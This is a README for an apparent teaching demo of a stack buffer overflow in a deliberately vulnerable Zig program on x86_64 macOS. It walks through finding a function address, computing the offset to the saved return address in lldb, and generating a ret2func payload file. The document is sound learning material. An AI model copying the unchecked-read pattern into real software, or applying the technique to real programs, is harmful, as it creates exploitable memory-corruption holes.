# first-step: Buffer Overflow → ret2func

A hands-on demo of a classic stack buffer overflow leading to a ret2func exploit,
implemented in Zig targeting x86_64 macOS (Rosetta).

## Vulnerability

`readFile` allocates a 32-byte stack buffer but reads `file_size` bytes into it
with no bounds check — mirroring the classic C pattern:

```c
char buf[32];
bzero(buf, 32);
int file_size = get_file_size(f);
fgets(buf, file_size, f);  // overflow if file_size > 32
```

Zig equivalent in `src/main.zig`:

```zig
var buf: [32]u8 = std.mem.zeroes([32]u8);
const file_size = (try file.stat(io)).size;
const ptr: [*]u8 = @ptrCast(&buf);         // unchecked pointer
_ = try file.readPositionalAll(io, ptr[0..@intCast(file_size)], 0);
```

## Goal

Redirect execution to `secretFunction` (which is never called legitimately)
by overwriting the saved return address on the stack.

## Setup

```sh
# Requires Zig 0.16.0
zig build -Doptimize=ReleaseFast -Dtarget=x86_64-macos
```

## Exploit Steps

### 1. Find `secretFunction`'s address

```sh
nm zig-out/bin/first_step | grep secret
# e.g. 0000000100003910 T _secretFunction
```

### 2. Find the offset from `buf` to saved `rip`

Open lldb with ASLR disabled and set a breakpoint on `readFile`:

```sh
lldb ./zig-out/bin/first_step
(lldb) settings set target.disable-aslr true
(lldb) breakpoint set --name readFile
(lldb) run overflow.txt
```

When stopped, read the addresses:

```
(lldb) p/x (uintptr_t)&buf    # e.g. 0x3011c13f0
(lldb) register read rbp       # e.g. 0x3011c1490
```

Calculate the offset:

```
offset = (rbp + 8) - buf_addr
       = (0x3011c1490 + 8) - 0x3011c13f0
       = 168
```

Stack layout at the point of overflow:

```
[ buf          :  32 bytes ]  ← overflow starts here
[ ...padding   : 136 bytes ]  ← locals, alignment
[ saved rbp    :   8 bytes ]
[ saved rip    :   8 bytes ]  ← overwrite this at offset 168
```

### 3. Generate the payload

```sh
python3 gen.py <secret_addr> <offset> > overflow.txt
# e.g.
python3 gen.py 0x100003910 168 > overflow.txt
```

`gen.py` produces: `'A' * offset + little-endian(secret_addr)`

### 4. Trigger the exploit

```sh
# Remove the breakpoint and re-run
(lldb) breakpoint delete 1
(lldb) run overflow.txt
```

Expected output:

```
Contents: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
This is a secret function that should not be called.
```

## Why it works

| Step | What happens |
|------|-------------|
| File read | `readPositionalAll` writes `offset+8` bytes starting at `buf` |
| Bytes 0–(offset-1) | Overwrite `buf`, locals, saved `rbp` with `'A'` |
| Bytes offset–offset+7 | Overwrite saved `rip` with `secretFunction` address |
| `readFile` returns | CPU pops forged `rip`, jumps to `secretFunction` |
| `secretFunction` | Prints message, calls `process.exit(0)` to avoid stack unwind crash |
